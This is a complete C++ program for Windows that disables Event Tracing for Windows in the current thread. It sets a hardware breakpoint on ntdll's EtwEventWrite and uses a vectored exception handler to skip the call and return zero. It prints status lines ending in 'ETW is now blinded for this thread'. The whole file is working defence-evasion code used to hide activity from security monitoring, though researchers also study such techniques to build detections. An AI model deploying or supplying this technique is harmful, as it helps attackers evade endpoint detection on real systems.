#include <windows.h>
#include <evntprov.h>
#include <stdio.h>

static PVOID g_EtwEventWrite = nullptr;

LONG WINAPI VEHandler(PEXCEPTION_POINTERS pExceptionInfo) {
    if (pExceptionInfo->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    PCONTEXT ctx = pExceptionInfo->ContextRecord;

    if ((ctx->Dr6 & 0x1) && ctx->Rip == (DWORD64)g_EtwEventWrite) {
        ctx->Rax = 0;
        ctx->Rip = *(DWORD64*)ctx->Rsp;
        ctx->Rsp += 8;
        ctx->Dr6 = 0;
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    return EXCEPTION_CONTINUE_SEARCH;
}

bool SetHWBP(PVOID Address, int regIndex) {
    CONTEXT ctx = {};
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    HANDLE hThread = GetCurrentThread();

    if (!GetThreadContext(hThread, &ctx))
        return false;

    DWORD_PTR* dr = nullptr;
    if (regIndex == 0) dr = &ctx.Dr0;
    else if (regIndex == 1) dr = &ctx.Dr1;
    else return false;

    *dr = reinterpret_cast<DWORD_PTR>(Address);

    int shift = regIndex * 2;
    ctx.Dr7 = (ctx.Dr7 & ~(0x3ull << shift)) | (0x1ull << shift);

    int rwLenShift = 16 + (regIndex * 4);
    ctx.Dr7 &= ~(0xFull << rwLenShift);

    ctx.Dr6 = 0;

    return SetThreadContext(hThread, &ctx);
}

typedef ULONG (NTAPI* EtwEventWrite_t)(REGHANDLE, PCEVENT_DESCRIPTOR, ULONG, PEVENT_DATA_DESCRIPTOR);

int main() {
    if (!AddVectoredExceptionHandler(1, VEHandler)) {
        printf("[-] AddVectoredExceptionHandler failed\n");
        return 1;
    }

    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        printf("[-] ntdll not found\n");
        return 1;
    }

    g_EtwEventWrite = (PVOID)GetProcAddress(hNtdll, "EtwEventWrite");
    if (!g_EtwEventWrite) {
        printf("[-] EtwEventWrite not found\n");
        return 1;
    }

    printf("[+] EtwEventWrite @ %p\n", g_EtwEventWrite);

    if (!SetHWBP(g_EtwEventWrite, 0)) {
        printf("[-] SetHWBP failed\n");
        return 1;
    }

    printf("[+] Hardware breakpoint set on Dr0\n");

    EtwEventWrite_t pEtwEventWrite = (EtwEventWrite_t)g_EtwEventWrite;
    ULONG status = pEtwEventWrite(0, NULL, 0, NULL);
    printf("[+] EtwEventWrite returned: 0x%lX\n", status);

    printf("[+] ETW is now blinded for this thread\n");

    return 0;
}